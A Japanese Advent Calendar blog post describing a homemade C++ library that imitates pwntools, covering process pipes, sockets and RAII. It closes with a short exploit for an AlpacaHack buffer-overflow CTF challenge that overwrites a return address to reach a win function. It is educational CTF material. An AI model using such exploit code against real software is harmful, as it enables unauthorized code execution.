# C++でpwnライブラリを作ってみた

## はじめに

今回Advent Calendarの参加に際して、お世話になった諸先輩方と迷惑をかけた方々に感謝と謝罪の気持ちをもって記事を始めようと思います。

さて私の記事のテーマですが、タイトルにあるようにC++でpwntoolsのよく使う機能を再現してみたかったという話になります。自分自身がpwnに取り組むにあたり、普段使うtoolsを再現してみるというのは面白い試みではないでしょうか。
pwntoolsを選んだことに特に理由はありません。なんとなくかっこいいものを、かつ普段から触れる頻度の高いものを選びました。

今回の作成では、人間がコーディングしてAIがレビューする前代未聞のごみ手法を基本として開発しました。その都合上、明らかに現代の開発物とは思えないクオリティの低さが各所で露呈しますがご容赦ください。
また本記事は初学者を対象としています。なぜなら書いた人間が初学者だから。したがって普段から技術に触れられている皆々様にとっては稚拙な内容かもしれません。あたたかな気持ちで見守っていただけると幸いです。

では、実装した機能を簡単に紹介しながら、難しかったところや面白い部分を振り返っていこうと思います。以下のコードはLinux、C++17を前提としています。

## 作成物

ソースの全体は[**ここ**](./pwncpp)にあります。

ライブラリ名は`pwncpp`です。現在は次の機能があります。

| 機能 | 内容 |
| --- | --- |
| ローカルプロセスとの通信 | `Process`で子プロセスを起動し、標準入出力を通じて通信する |
| TCP通信 | `Remote`でホストとポートを指定して接続する |
| 送信 | `send`でバイト列を送り、`sendline`で末尾に改行を付けて送る |
| 受信 | `recv`・`recvn`・`recv_until`・`recvline`で、最大サイズ・固定長・区切り・改行に応じて受信する |
| 整数とバイト列の変換 | `pack64_le`・`unpack64_le`で64ビット整数と8バイトのリトルエンディアン表現を相互変換する |
| ログ表示 | 送受信したバイト列をテキストや16進ダンプで表示する |
| 対話への切り替え | `interactive`で標準入力・標準出力と接続先の間を中継する |
| 静的ライブラリとしての利用 | `libpwncpp.a`を利用側のプログラムへリンクする |

もちろんほかにも様々な機能を追加してみたり、意味もないようなお遊び機能で自己満足に浸りたい気持ちはあったのですが、いかんせん私の能力のせいで十分に楽しむことができませんでした。

## ローカルへのアタッチ

### Processクラス

ローカルへのアタッチとして、とりあえずユーザー側から子プロセスを起動し、その入出力を管理できるようにすることを最低限の実装としています。

#### forkとexec

登場するプロセスは二つで、いわゆるCTFの問題のプロセス、そしてそのプロセスに対してデータを送受信するプロセスです。今回は後者を親プロセス、前者を子プロセスとして設計しました。

親子のプロセスを作成するのには、Linuxなどで利用できる`fork`関数を使います。`fork`では、実行したプロセスを親プロセスとして、プロセスの内容をコピーしたような子プロセスを作成することができます。
このとき`fork`が実行された時点でのプロセスの状態は多くが子に引き継がれます。ソースコード単位で言えば、成功したときには`fork`から戻るプロセスが2つに増え、同じコードをそのあと実行していくようなイメージでしょう。ただし、メモリは親子それぞれのものなので、片方の普通の変数を書き換えればもう片方も変わる、というわけではありません。

いやいやバカ言っちゃいけないよお兄さん、同じコードが実行されるなら親と子で異なる処理を行うのは無理じゃないかと思った方もいてほしいと思っています。私はそうでした。
実は`fork`の戻り値が異なるため、それで条件分岐を行うことで、処理を分けることができます。各プロセスにはOSから固有の番号が割り当てられ、これをPID（プロセスID）と呼びます。`fork`の戻り値の型は`pid_t`で、子プロセス側では`0`、親プロセス側では子プロセスのPID、失敗時には親へ`-1`が返ります。子側に返る`0`は、その子自身のPIDという意味ではありません。

処理を分けた後の各プロセスでは事前準備を行います。その後、子プロセス側ではexec系の関数を呼びます。execは抽象的に言うと、プロセスの上書きです。今回は`execv`を用いて、実行させたいファイルのパスと引数の配列を渡し、子プロセスをそのプログラムへ置き換えます。`fork`のようにプロセスがもう一つ増えるわけではなく、PIDもそのままです。

分岐と置き換えの部分だけを抜き出すと、次のようになります。ここでは説明のために`/bin/cat`を起動しています。

```cpp
const pid_t pid = ::fork();
if (pid == -1) {
    throw std::runtime_error("fork failed");
}

if (pid == 0) {
    // 実際には、ここで後述のパイプへの接続を行う。
    char program[] = "cat";
    char* argv[] = {program, nullptr};

    ::execv("/bin/cat", argv);

    // execvに成功した場合、この先には戻ってこない。
    std::perror("execv");
    ::_exit(1);
}

// 親側ではpidが子のPIDになっている。
```

`argv`の最後は`nullptr`にします。また、exec系の関数は成功すると元のコードへ戻ってきません。戻ってきたときは失敗なので、この例では診断を表示して子を終了させています。

#### パイプと送受信

前述したものを利用することで、通信したい対象のプロセスと、そのプロセスにデータを送受信する予定のプロセスを立ち上げることができました。ですがこのままでは、双方が標準入出力の接続先を引き継ぐだけで、親子の間に専用の通信路はできていません。

ここでパイプとFDを使います。パイプとは、カーネルが管理する、書き込み端と読み取り端を持つ通信路です。書いたデータはカーネル内のバッファに入り、読み取り端から取り出すことができます。親子から同じパイプを参照できれば、異なるプロセス間でデータをやり取りできるわけです。

また、これらのパイプの端などを表すのがFD（ファイルディスクリプタ）です。先ほどパイプを参照できれば、という表現をしましたが、そのプロセスから端を参照するための番号がFDです。プロセスが`5`というFDに書き込もうとしたとき、OS側はそのプロセスのFD表を調べて、どこへ書き込むかを決めます。同じ`5`でも、別のプロセスでは別のものを指している場合があります。

FDはパイプだけを表しません。標準入力は`0`、標準出力は`1`、標準エラー出力は`2`というFDで、端末から起動したプログラムならその接続先はターミナルであることが多いです。もちろんファイルなどへ接続されている場合もあります。

また、`fork`と関連したFDの特徴があります。各プロセスは固有のFD表を持ちますが、`fork`のときには子へその表が引き継がれます。表は親子で別々でも、引き継いだ各FDが参照する入出力資源は共有されます。もし標準出力の先がターミナルではなくテキストファイルであるプロセスが`fork`した場合、その後の子プロセスの出力も同じファイルに来るというわけです。

このようなパイプとFDの特徴を利用し、親子プロセス間でデータを送受信できるようにします。
まず親プロセスで`pipe`関数を実行します。引数として`int fds[2]`のような配列を渡すと、成功時には`fds[0]`へ読み取り端、`fds[1]`へ書き込み端のFD番号が格納されます。

Linuxの通常のパイプは一方向通信です。今回は2プロセス間の相互通信、送受信を実現したいので、親から子へ送るパイプと、子から親へ送るパイプの2つを用意します。パイプを`fork`より前に作っておけば、そのFD表を引き継いだ子プロセスが爆誕、結果として2つのパイプを用いて相互通信できるようになるわけですね。

接続の向きを整理すると次のようになります。

```text
親の書き込み to_child[1]   → パイプ → 子の読み取り to_child[0]
子の書き込み from_child[1] → パイプ → 親の読み取り from_child[0]
```

子プロセス側は最終的にCTFの問題などのプログラムへ置き換わります。このようなプログラムでは、例えば出力に`printf`、入力に`fgets`や`read`などを使って標準入出力からやり取りします。そこで、子側の標準入出力の接続先を、作成したパイプへ付け替える必要があります。

ここで用いるのが`dup2`関数です。`dup2(oldfd, newfd)`は、`newfd`が`oldfd`と同じ入出力資源を参照するようにします。今回は子側で、次のように接続します。

```cpp
// fork前に作った2つのパイプを、子側の標準入出力へ接続する部分。
if (::dup2(to_child[0], STDIN_FILENO) == -1) {
    std::perror("dup2 stdin");
    ::_exit(1);
}
if (::dup2(from_child[1], STDOUT_FILENO) == -1) {
    std::perror("dup2 stdout");
    ::_exit(1);
}
```

`STDIN_FILENO`は`0`、`STDOUT_FILENO`は`1`です。これで、子が標準入力から読み取ると親からのデータが入り、標準出力へ書くと親へデータが届く形になります。`printf`の出力先を変えるのは2つ目の`dup2`ですね。

一応、面倒くさい話ではありますが、利用しないFDは閉じておく必要があります。今回で言うと、親は`to_child[0]`と`from_child[1]`、子は`to_child[1]`と`from_child[0]`を使いません。さらに子では、`dup2`した後の元の`to_child[0]`と`from_child[1]`も閉じます。標準入力・標準出力という別のFDが同じパイプを参照しているので、そちらから引き続き利用できます。

これは保守のためだけではなく、EOFの届き方にも関係します。パイプでは、書き込み端を参照するFDがすべて閉じられ、残っていたデータも読み終わると、読み手にEOFが届きます。使わない書き込み端をどこかに残していると、読み手がいつまでも「まだ書き手がいる」として待つ場合があります。面倒ですが大事みたいですね。

ここまでの処理を実際の順番で並べると、次のようになります。

| 段階 | 親側 | 子側 |
| --- | --- | --- |
| `fork`前 | `pipe`を2回呼び、`to_child`と`from_child`を作る | まだ存在しない |
| `fork`後 | 使わない端を閉じ、送信用・受信用のFDを保存する | 使わない端を閉じる |
| 入出力の接続 | 保存したFDを使う | `dup2`で標準入出力を接続し、元のFDを閉じる |
| 通信の開始 | 送受信メソッドを呼ぶ | `execv`で対象を実行する |

#### 実際の送受信

子プロセス側は標準入出力に関する関数に従って読み書きします。一方親プロセス側では、こちらで実際の送受信を設定してあげる必要があります。具体的には、部分的な読み書きや、失敗、シグナルによる中断なども考えなければいけません。今回は`write`と`read`を用いました。C++からも利用できる、OSの入出力に近い関数です。

どちらもFD、バッファの先頭アドレス、処理するバイト数を引数に取ります。第2引数について`write`へ渡すのは送るデータのアドレスで、`read`へ渡すのは読み取ったデータを保存する領域のアドレスです。後者には指定した量を書き込める容量が必要です。

少し面白いのは、`read`や`write`が指定した量を一度ですべて処理するとは限らないことです。要求より少ない量でも、それだけでエラーになるわけではありません。その代わり戻り値として実際の処理量を返します。6バイト書き込めたら`6`、8バイト読み込めたら`8`です。戻り値は`ssize_t`という符号付きの型で、失敗したときは`-1`が返り、区別できるようになっています。また、正のサイズを要求した`read`が`0`を返したらEOFです。

幸いなことにこのような設計のおかげで、何バイト処理できたのかを把握することができます。全量を書き込みたいなら、実際に書けた量だけポインタを進め、残りの量を指定して再び`write`します。

`read`や`write`を用いて、より使いやすい関数を作れます。`recvn`は指定した量がそろうまで読み、途中でEOFやエラーになったら例外にしています。一方、`recv`は最大量までの受信であり、常に指定量を返すものではありません。`recv_until`は、指定した区切りが見つかるまで読みます。

このような関数を作るにあたって、先ほど述べた失敗や中断の処理も必要です。`read`や`write`は失敗時に`-1`を返すので、まず戻り値で失敗を判定します。その原因を示すエラー番号が入るのが`errno`です。成功しても以前の値が残ることがあるため、失敗したことを確認してから参照します。

ただし、シグナルによる中断は再試行する形にしました。シグナルとはOSなどがプロセスへ送る通知で、さまざまな種類があります。コマンドラインから何かを実行していて、急に中断させたくなったときにCtrl+Cを押すことがありませんか？このときに送られる`SIGINT`もその一種で、既定では受け取ったプロセスが終了します。シグナルの種類や設定によって、終了以外の処理をする場合もあります。

今回対策するのは、シグナルによるシステムコールの中断を示す`EINTR`です。シグナルを受け取った際の処理によって、待機中の`read`や`write`が中断され、`-1`を返して`errno`に`EINTR`が設定されることがあります。`EINTR`が起こるとき、常に異常が起こっているわけではありません。割り込みの通知など、正常な制御の一部として起こることもあります。

この場合、その呼び出しでは読み書きが進まないまま戻ってくるため、今回のように通信を続けたい場合は、もう一度`read`や`write`を呼ぶ必要があります。したがって、`errno`が`EINTR`である場合は再試行し、それ以外の失敗は例外で呼び出し元へ知らせる設計にしています。

実際の`Process::recv_raw`は次のような形です。`reader_`は読み取り用FDを管理するメンバで、このあと説明します。

```cpp
std::string Process::recv_raw(std::size_t max_size) {
    if (max_size == 0) {
        return {};
    }
    std::string buf(max_size, '\0');

    while (true) {
        const ssize_t bytes_read = ::read(reader_.get(), buf.data(), max_size);

        if (bytes_read == -1) {
            if (errno == EINTR) {
                continue;
            }
            throw std::runtime_error("Process::recv: read failed");
        }
        if (bytes_read == 0) {
            throw EOFError("Process::recv: EOF");
        }

        buf.resize(static_cast<std::size_t>(bytes_read));
        return buf;
    }
}
```

まず書き込み先として使える長さの`std::string`を用意し、実際に読めた量へ縮めてから返します。`std::string`は途中にNULを含むバイト列も保持できます。ここで使う`EOFError`は`std::runtime_error`から派生させた型で、EOFとそれ以外の失敗を区別するためのものです。

ちなみに、内部の`write_all`は`bool`で成否を返し、それを呼ぶ`Process::send_raw`が失敗を例外へ変換しています。すべての層で例外を投げているわけではありません。こうして処理をまとめておけば、ほかの関数では毎回煩雑な判定をしなくてよくなります。


#### 子プロセスの回収

各プロセスのやるべきことは大体こんな感じですが、親プロセスはその名前の通り、子供を管理し、監視する立場にあります。また親が子の終了を見届ける処理まで担当します。

子が終了しても、親がまだ終了情報を受け取っていない間は、子はゾンビプロセスとして最低限の情報を残します。この終了情報を受け取り、回収するために使うのが`waitpid`です。今回は`waitpid(pid, &status, 0)`の形で、自分の子のPIDを指定して終了を待ちます。すでに終了していれば、その情報を受け取って戻ります。

親が先に終了した場合には、子はinitやsubreaperなど別のプロセスに引き取られます。これはOSの仕組みであって、それ自体が必ず異常というわけではありません。ただ、今回のライブラリでは、自分が起動した子の管理を親側で終えたいという方針にしています。

実装では、`waitpid`が`EINTR`で中断された場合も、その呼び出しを再試行します。終了情報は`status`に格納されますが、現在の公開`wait()`は回収を担当し、子の終了コードの評価までは行っていません。

ここで大事なのは、`waitpid`は子を終了させる関数ではないことです。相手がずっと動いていれば、こちらも待ち続けます。今回の`close()`やデストラクタは通信FDを閉じてから子を待ちます。

#### クラスの作成

さて大まかな構想を話したところで、いい加減C++の話をしましょう。まぁやっぱりオブジェクト指向と言えばクラスとインスタンスですよね。今回も例にもれずクラスを作っています。それが`Process`クラスです。

現在の実装では、コンストラクタは未起動の状態を作り、`start()`でパイプの作成と`fork`・`execv`を行います。メンバにPIDと通信に使うFDを保存し、送受信のメソッドを利用できるようにしています。`close()`はFDを閉じてから子を回収します。デストラクタもFDの解放と、まだ管理している子の回収を試みます。

個々のメソッドの実装を除き、全体としては難しいことは特にしていません。ですがせっかくなので私が初めて知った単語について書きたいと思います。それがRAIIです。

RAIIとはResource Acquisition Is Initializationの略だそうです。リソースの所有をオブジェクトの寿命に結びつけ、デストラクタで解放するというC++の基本イディオムです。

今回はこの考えをもとに、FDを管理する`ScopedFd`クラスを作成しました。構造が分かる部分だけ抜き出すと、次のようになります。

```cpp
class ScopedFd {
private:
    int fd_;

public:
    explicit ScopedFd(int fd) : fd_(fd) {}

    ScopedFd(const ScopedFd&) = delete;
    ScopedFd& operator=(const ScopedFd&) = delete;

    ScopedFd(ScopedFd&& other) noexcept : fd_(other.fd_) {
        other.fd_ = -1;
    }

    ~ScopedFd() {
        if (fd_ >= 0 && ::close(fd_) == -1) {
            std::perror("close");
        }
    }

    int get() const {
        return fd_;
    }
};
```

コンストラクタで受け取ったFD番号を保存し、オブジェクトが破棄されるときに`close`を呼びます。ムーブではFD番号を渡した後、元を`-1`にして解放の責任を手放します。

`Process`クラスが所有するのはこの`ScopedFd`のインスタンスです。パイプ作成後にFDを渡した時点で、解放の責任も譲渡したと考えることができます。ただし`ScopedFd`が担当するのはFDの解放で、子の回収は`Process`の担当です。このようにしてクラスの作成と、RAIIに基づく責任の分離を行いました。

#### 実際に使うと

例えば`cat`へ1行を送って、そのまま返ってきたものを受け取るなら、次のように書けます。

```cpp
#include "process.hpp"

#include <csignal>
#include <cstdio>
#include <exception>
#include <iostream>

int main() {
    if (std::signal(SIGPIPE, SIG_IGN) == SIG_ERR) {
        std::perror("signal");
        return 1;
    }

    try {
        Process proc;
        char program[] = "cat";
        char* argv[] = {program, nullptr};
        proc.start("/bin/cat", argv);

        proc.sendline("Hello");
        std::cout << proc.recvline();

        proc.close();
        return 0;
    } catch (const std::exception& e) {
        std::cerr << e.what() << '\n';
        return 1;
    }
}
```

#### だいたい

以上でローカルへのアタッチはほぼほぼ文字起こしできました。もちろん、まだ説明していない細かなエラー処理や、受信バッファを使う関数もありますが、少々本題から外れるため、ここでは説明を省略します。実装の全体が気になる方は、`process.cpp`、`scoped_fd.hpp`、`io.cpp`あたりをご確認ください。

## リモートへのアタッチ

### Remoteクラス

ここから私の知らない話をする段階に入っていきます。残念ながらこれを書いた人は無知蒙昧なのでここからAIや検索のコピペなどが増えるでしょう。ご容赦ください。

さて、ローカルで動くようになったので、次はリモートです。今回作った`Remote`は、相手が用意したTCPの待受先へ接続して、データを送受信するクラスです。相手側のプログラムの起動や管理はサーバー側に任せ、こちらは接続先のホストとポートを指定します。

ホストは接続先の名前やIPアドレス、ポートはそのホスト内のどの待受先へ接続するかを指定する番号です。この2つを指定できれば、送受信を始められるようにしたいわけですね。

#### 接続先を探す

まずホスト名とポートから、OSへ渡せる接続先情報を取得する必要があります。ここで使うのが`getaddrinfo`です。名前からアドレスを調べる処理などをまとめて任せることができ、結果は`addrinfo`という構造体のリストとして返されます。

なぜリストなのかというと、1つのホスト名に複数のアドレスが対応する場合があるからです。IPv4の候補もあればIPv6の候補もあり、最初の1つが接続できるとは限りません。そこで今回は、返された候補を順番に試すことにしました。

`getaddrinfo`の結果は、使い終わったら`freeaddrinfo`で解放します。先ほどのFDと同じように、こちらも所有者を決めておきたいですね。今回は自作クラスを増やす代わりに、解放用の関数を指定できる`std::unique_ptr`を使いました。

#### ソケットを作って接続する

パイプの代わりに、通信の窓口としてソケットを作ります。`socket`が成功すると、そのソケットを表すFDが返ります。TCPでは、この1つのソケットFDから送信も受信もできます。

そのFDと接続先の情報を`connect`へ渡すと、接続を試みます。今回のブロッキング接続では、成功すると`0`、失敗すると`-1`が返ります。ある候補に接続できなかったら、そのソケットを閉じて次の候補用に作り直します。すべて失敗したら例外です。

実際のコンストラクタは次のようになりました。`socket_`は`ScopedFd socket_{-1};`として宣言したメンバです。

```cpp
Remote::Remote(const std::string& host, int port) {
    if (host.empty()) {
        throw std::invalid_argument("Remote: host is empty");
    }
    if (port < 1 || port > 65535) {
        throw std::invalid_argument("Remote: port must be 1..65535");
    }

    addrinfo hints{};
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;
    hints.ai_protocol = IPPROTO_TCP;

    addrinfo* raw = nullptr;
    const std::string service = std::to_string(port);
    const int result =
        ::getaddrinfo(host.c_str(), service.c_str(), &hints, &raw);

    if (result != 0) {
        throw std::runtime_error(
            std::string("Remote: getaddrinfo failed: ")
            + ::gai_strerror(result));
    }

    std::unique_ptr<addrinfo, decltype(&::freeaddrinfo)>
        addresses(raw, &::freeaddrinfo);

    for (addrinfo* p = addresses.get(); p != nullptr; p = p->ai_next) {
        const int fd = ::socket(p->ai_family, p->ai_socktype, p->ai_protocol);
        if (fd == -1) {
            continue;
        }

        if (!socket_.reset(fd)) {
            throw std::runtime_error("Remote: close failed");
        }

        if (::connect(socket_.get(), p->ai_addr, p->ai_addrlen) == 0) {
            return;
        }

        if (!socket_.reset()) {
            throw std::runtime_error("Remote: close failed");
        }
    }

    throw std::runtime_error("Remote: all connection attempts failed");
}
```

`AF_UNSPEC`はIPv4・IPv6のどちらか一方に絞らない指定で、`SOCK_STREAM`と`IPPROTO_TCP`でTCPの候補を求めています。`getaddrinfo`の失敗判定は`-1`ではなく、戻り値が`0`以外かどうかです。そのエラー番号を`gai_strerror`へ渡すと、説明を得られます。

少々長くなりましたが、候補リストは`addresses`、通信FDは`socket_`が所有します。コンストラクタの途中で例外が出ても、それまでに構築されたメンバやローカル変数は破棄されるので、それぞれが解放を担当できます。`Remote`そのものの構築が完了していない場合でも、メンバの`ScopedFd`に任せられるわけです。

なお、現在の接続処理にはよくあるタイムアウトを設けていません。時間と頭が足りなかったのです。

#### 送受信で変わるところ

部分的な送受信や`EINTR`の扱いは前に書いた通りなので、ここではリモートで変わる部分だけにします。今回、ソケットへの送信には`::send`、受信には`::recv`を使いました。

`Remote::send_raw`の送信呼び出し部分は次のようになっています。`sent`はここまでに送信できた量です。

```cpp
const ssize_t bytes_sent = ::send(
    socket_.get(), data + sent, size - sent, MSG_NOSIGNAL);
```

最後の`MSG_NOSIGNAL`は、この送信で`SIGPIPE`を発生させないための指定です。ただし相手が切断していた場合の`EPIPE`などのエラーまで消えるわけではありません。

`Remote::recv_raw`側の受信呼び出し部分はこちらです。`buffer`には`max_size`バイトの書き込み領域をあらかじめ用意しています。

```cpp
const ssize_t bytes_received =
    ::recv(socket_.get(), buffer.data(), max_size, 0);
```

最後の`0`は追加のフラグなしという指定です。`max_size`が正の場合、相手が送信を終了し、残っていたデータも読み終えると、`recv`は`0`を返します。この場合はEOFとして扱います。接続リセットなどは別のエラーになり、どんな切断も同じ結果になるわけではありません。

#### 同じ関数を使いたい

ここまでで接続と最低限の送受信はできそうです。ですが、ローカルでは`recvline`、リモートでは別の関数、となると使うときに面倒ですし、同じ区切り検索をもう一度実装するのも気が進みません。

そこで、送受信の共通部分を`Tube`クラスへまとめ、`Process`と`Remote`が継承するようにしました。送信に関係する宣言だけを抜き出すと、次のようになります。

```cpp
class Tube {
public:
    virtual ~Tube() noexcept = default;

    void send(const char* data, std::size_t size);
    void send(const std::string& data = "");
    void sendline(const std::string& data = "");

protected:
    virtual void send_raw(const char* data, std::size_t size) = 0;

    // 受信など、ほかの宣言は省略。
};
```

`send_raw`を仮想メソッド（`virtual`）にすることで、実際のオブジェクトの種類に応じた処理を呼び出せます。末尾の`= 0`は、この処理を継承先に実装してもらうための指定です。`Process`と`Remote`は、それぞれの`send_raw`でパイプやソケットへの送信を担当します。

例えば`sendline`から送信する流れは次の通りです。ここでは流れが見えるように、送信ログの処理を省略しています。

```cpp
void Tube::sendline(const std::string& data) {
    send(data + "\n");
}

void Tube::send(const std::string& data) {
    send(data.data(), data.size());
}

void Tube::send(const char* data, std::size_t size) {
    if (size == 0) {
        return;
    }
    send_raw(data, size);
}
```

まず改行を付けた文字列を`send`へ渡し、そこからデータのアドレスと長さを受け取る`send`を呼びます。その最後にある`send_raw`が、通信方式ごとの実装へ切り替わる部分です。実際のインスタンスが`Process`ならパイプへの書き込み、`Remote`ならソケットへの送信になるわけです。

```text
Processのsendline → Tube::sendline → Tube::send → Process::send_raw → write_all
Remoteのsendline  → Tube::sendline → Tube::send → Remote::send_raw  → ::send
```

受信側の区切り検索や受信バッファも`Tube`が担当します。一方、パイプのFDと子プロセスのPIDは`Process`、ソケットFDは`Remote`が所有します。送受信の共通する手順を`Tube`へまとめ、通信方式ごとの処理や資源の管理は、それぞれのクラスに任せる形です。

#### 接続を閉じる

リモートでは、自分の子プロセスを管理しているわけではないので、終了時に`waitpid`する相手はありません。`Remote::close()`は内部バッファを破棄してソケットFDを閉じます。

```cpp
void Remote::close() {
    clear_recv_buffer();

    if (!socket_.reset()) {
        throw std::runtime_error("Remote::close: close failed");
    }
}
```

ここでもFDの管理には`ScopedFd`を使っているので、`socket_.reset()`でFDを閉じられます。明示的に閉じなかった場合も、オブジェクトが破棄されるとメンバの`ScopedFd`がFDを解放します。

以上で、ローカルとリモートの両方を似た書き方で扱えるようになりました。リモートの実装全体は`remote.cpp`、共通の送受信処理は`tube.cpp`にまとめています。

## 実際の解答
### テンプレート

ここまでで、ローカルとリモートのどちらでも同じように送受信できるようになりました。毎回接続の準備から書くのも面倒なので、利用用のテンプレートを作成しました。(AIが)

```cpp
#include "process.hpp"
#include "remote.hpp"
#include "packing.hpp"

#include <csignal>
#include <cstdio>
#include <exception>
#include <iostream>
#include <memory>
#include <stdexcept>
#include <string>

void exploit(Tube& io);

std::unique_ptr<Tube> start(int argc, char* argv[]) {
    const std::string mode = argc > 1 ? argv[1] : "local";

    if (mode == "local" && argc <= 3) {
        std::string path = argc == 3
            ? argv[2] : "./test/basic-buffer-overflow/chal";
        char* child_argv[] = {path.data(), nullptr};

        auto io = std::make_unique<Process>();
        io->start(path.c_str(), child_argv);
        return io;
    }
    if (mode == "remote" && argc == 4) {
        return std::make_unique<Remote>(argv[2], std::stoi(argv[3]));
    }

    throw std::invalid_argument(
        std::string("usage: ") + argv[0]
        + " [local [program] | remote <host> <port>]");
}

int main(int argc, char* argv[]) {
    if (std::signal(SIGPIPE, SIG_IGN) == SIG_ERR) {
        std::perror("signal");
        return 1;
    }

    try {
        auto io = start(argc, argv);
        io->set_debug(true);
        exploit(*io);
        return 0;
    } catch (const std::exception& e) {
        std::cerr << e.what() << '\n';
        return 1;
    }
}

void exploit(Tube& io) {

    io.sendline(payload);

}
```

`start()`が接続の準備、`main()`が全体の実行、`exploit()`にてペイロードを書きます。`start()`からは`std::unique_ptr<Tube>`で返すので、`main()`では接続方式の違いを意識せずに扱えます。


### Alpacahack 解いてみた

最後に[Alpacahack](https://alpacahack.com/)の簡単な問題をこのテンプレートを利用して解いてみようと思います。
問題はDaily Alpacahackの[Basic Buffer Overflow](https://alpacahack.com/challenges/basic-buffer-overflow)です。

PIEの影響下でmainの先頭アドレスが勝手にリークしてくれるので、win,mainのシンボル情報からオフセットを求めて、ロードされたwinのアドレスを計算、BOFにてリターンアドレスを書き換える問題です。

以下がテンプレートにおけるexploitの部分、ペイロードです。

```cpp
void exploit(Tube& io) {
    io.set_debug(true);
    io.recv_until("address of main function: 0x");
    std::string main_addr = io.recvn(12);
    main_addr = "0000" + main_addr;
    size_t addr = std::stoull(main_addr, nullptr, 16);
    size_t win_addr = 0x00000000000011dc - 0x0000000000001200 + addr;
    io.recv_until("input > ");
    io.send(repeat("a", 0x48));
    io.sendline(pack64_le(win_addr));
}
```


普通にC++を知らな過ぎるだけなのですが、std::stringでは+演算子は定義されていますが、*演算子は定義されていないそうです。初耳でした。恥です。なのでpwntoolsでよく使う
```python
b'a'*(0x48)
```
のような記述がそのままできません。仕方がないのでrepeat()とかいう絶対既にどこかで作られているであろう関数も作りました。
他は大体同じです。強いて言うならstd::stringに慣れないため、std::stoullがぱっと出で来ないあたりが面倒でしょうか。

今回の問題ではこれでwin関数へ処理を移し、シェルを開くことができます。

## おわり

いかがだったでしょうか。稚拙な内容にも関わらずここまで読んでくれた方には感謝の念が絶えません。C++、もといコンパイラ型でソルバーを作成することに意味はあるのか？と言われてしまと、うなるしかないのですが個人的には楽しかったので結果オーライだと思います。

最後に皆様のCTFライフが、楽しさに満ちていることを祈ってAdvent Calendarの記事を締めくくりたいと思います。ありがとうございました。
